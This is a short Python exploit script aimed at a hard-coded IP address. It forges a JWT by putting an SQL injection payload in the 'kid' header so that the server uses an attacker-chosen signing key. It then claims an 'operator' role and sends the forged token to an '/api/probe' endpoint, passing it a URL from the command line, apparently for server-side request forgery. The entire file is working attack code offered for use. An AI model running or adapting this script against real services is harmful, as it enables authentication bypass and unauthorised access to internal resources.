import base64, hmac, hashlib, json, time, urllib.request, urllib.error, sys
B = "http://20.207.193.56:8796"
KEY = "mykey42"
KID = "' UNION SELECT 'mykey42' -- "
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def token(role="operator"):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":KID}).encode())
    p = b64u(json.dumps({"email":"agent72@example.com","role":role,"exp":int(time.time())+3600}).encode())
    sig = b64u(hmac.new(KEY.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
def probe(url):
    req = urllib.request.Request(B + "/api/probe", data=json.dumps({"url": url}).encode(),
        headers={"Content-Type":"application/json","Cookie": f"ct_session={token()}"})
    try:
        with urllib.request.urlopen(req, timeout=30) as r: return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code, e.read().decode(errors="replace")
    except Exception as e: return -1, str(e)[:200]
if __name__ == "__main__":
    st, body = probe(sys.argv[1])
    print(st)
    print(body[:5000])
